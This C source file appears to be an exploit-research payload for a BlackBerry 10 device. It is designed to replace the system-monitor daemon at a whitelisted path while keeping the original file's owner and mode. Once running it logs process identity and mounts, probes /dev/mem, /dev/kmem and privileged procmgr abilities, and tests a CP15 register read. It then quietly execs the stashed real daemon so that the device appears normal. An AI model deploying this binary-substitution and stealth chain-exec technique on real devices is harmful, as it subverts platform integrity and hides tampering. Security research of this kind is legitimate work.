/*
 * bootleg_payload.c — v2 boot-leg payload (note 65 Round 5 follow-up)
 *
 * Placed at the whitelisted sysmond path with OWNERSHIP/MODE PRESERVED
 * (chown apps:10089; chmod 555) — Round 5 proved that is what the
 * launcher's spawn gate checks.
 *
 * Boot-leg design (reviewer protocol):
 *   1. write report (uid/euid/ppid/cwd) to a PRE-CREATED 0666 file next
 *      to the payload (fallback /tmp), fsync.
 *   2. ability probes from INSIDE the launcher-spawned context: record
 *      errno only (no mutation).
 *   3. E1 probe: fork a child that attempts a CP15 MIDR read; the
 *      parent records the wait status (session-62 root lane got SIGILL).
 *   4. execve() the stock stash so the real monitor keeps running and
 *      the device behaves normally after the test.
 *
 * No launcher registration attempted (we know the spawn doesn't need
 * it; the attach timeout is expected and harmless).
 */
#include <fcntl.h>
#include <unistd.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <time.h>
#include <errno.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/procmgr.h>

extern char **environ;

#define REPORT_APP  "/apps/sys.sysmon.gYABgB0kStA2fqDfeIFBK.Bhe34/native/boot_report.txt"
#define REPORT_TMP  "/tmp/marker_boot.txt"
#define STASH       "/apps/sys.sysmon.gYABgB0kStA2fqDfeIFBK.Bhe34/native/sysmond.stash"
#define PKGNAME     "sys.sysmon.gYABgB0kStA2fqDfeIFBK.Bhe34"

static int g_fd = -1;

static void wstr(const char *s)
{
    if (g_fd >= 0) {
        ssize_t r = write(g_fd, s, strlen(s));
        (void)r;
    }
}

static void wfmt(const char *f, ...)
{
    char b[512];
    va_list ap;
    va_start(ap, f);
    vsnprintf(b, sizeof b, f, ap);
    va_end(ap);
    wstr(b);
}

static void child_census(void)
{
    /* child: attempt a PL0 CP15 read; expect SIGILL (session 62) */
    unsigned int v = 0;
    asm volatile("mrc p15,0,%0,c0,c0,0" : "=r"(v));
    (void)v;
    _exit(99);
}

int main(void)
{
    int fd;
    FILE *mf;
    time_t t;
    pid_t ch;
    int st;
    char *argv2[3];
    char cw[256];

    t = time(NULL);

    /* report: pre-created 0666 file next to payload, else /tmp */
    fd = open(REPORT_APP, O_WRONLY | O_APPEND);
    if (fd < 0)
        fd = open(REPORT_TMP, O_WRONLY | O_APPEND);
    g_fd = fd;

    if (g_fd >= 0) {
        wfmt("BOOT_REPORT ts=%ld pid=%d uid=%d euid=%d gid=%d ppid=%d\n",
             (long)t, (int)getpid(), (int)getuid(), (int)geteuid(),
             (int)getgid(), (int)getppid());
    }

    /* mount table (procfs on BB10 may not exist; best effort) */
    if (g_fd >= 0) {
        mf = fopen("/proc/mounts", "r");
        if (mf != NULL) {
            char line[256];
            while (fgets(line, sizeof line, mf) != NULL)
                wstr(line);
            (void)fclose(mf);
        } else {
            wstr("(no /proc/mounts)\n");
        }
    }

    /* ---- read-only context facts ---- */
    if (g_fd >= 0) {
        if (getcwd(cw, sizeof cw) == NULL)
            strcpy(cw, "(none)");
        wfmt("cwd=%s\n", cw);
    }

    /* ---- ability probes (non-mutating: errno only) ---- */
    if (g_fd >= 0) {
        int r;
        wstr("--- ability probes (safe) ---\n");
        errno = 0;
        r = (int)(long)open("/dev/mem", O_RDONLY);
        wfmt("probe open(/dev/mem) rc=%d errno=%d\n", r, errno);
        errno = 0;
        r = (int)(long)open("/dev/kmem", O_RDONLY);
        wfmt("probe open(/dev/kmem) rc=%d errno=%d\n", r, errno);
        errno = 0;
        r = procmgr_ability(0, PROCMGR_AID_INTERRUPT);
        wfmt("probe procmgr_ability(INTERRUPT) rc=%d errno=%d\n", r, errno);
        errno = 0;
        r = procmgr_ability(0, PROCMGR_AID_MEM_PHYS);
        wfmt("probe procmgr_ability(MEM_PHYS) rc=%d errno=%d\n", r, errno);
        errno = 0;
        r = procmgr_ability(0, PROCMGR_AID_SPAWN_SETUID);
        wfmt("probe procmgr_ability(SPAWN_SETUID) rc=%d errno=%d\n", r, errno);
    }

    /* ---- E1 probe: fork a child that tries a CP15 read ---- */
    ch = fork();
    if (ch == 0) {
        child_census();
    } else if (ch > 0) {
        if (waitpid(ch, &st, 0) > 0) {
            if (WIFSIGNALED(st))
                wfmt("e1_probe signaled sig=%d\n", WTERMSIG(st));
            else if (WIFEXITED(st))
                wfmt("e1_probe exit=%d\n", WEXITSTATUS(st));
        }
    } else {
        wfmt("fork failed errno=%d\n", errno);
    }

    if (g_fd >= 0) {
        (void)fsync(g_fd);
        (void)close(g_fd);
        g_fd = -1;
    }

    /* ---- chain-exec the stock stash so sysmond keep running ---- */
    /* pass OUR environment (the launcher's) — the stock binary crashes
       with an empty env (strlen SIGSEGV, measured in Round 4) */
    argv2[0] = (char *)PKGNAME;
    argv2[1] = NULL;
    execve(STASH, argv2, environ);

    /* if execve fails, note it and stay alive */
    fd = open(REPORT_APP, O_WRONLY | O_APPEND);
    if (fd >= 0) {
        char m[128];
        int n = snprintf(m, sizeof m, "execve_stash FAILED errno=%d\n", errno);
        (void)write(fd, m, n);
        (void)close(fd);
    }
    sleep(3600);
    return 0;
}
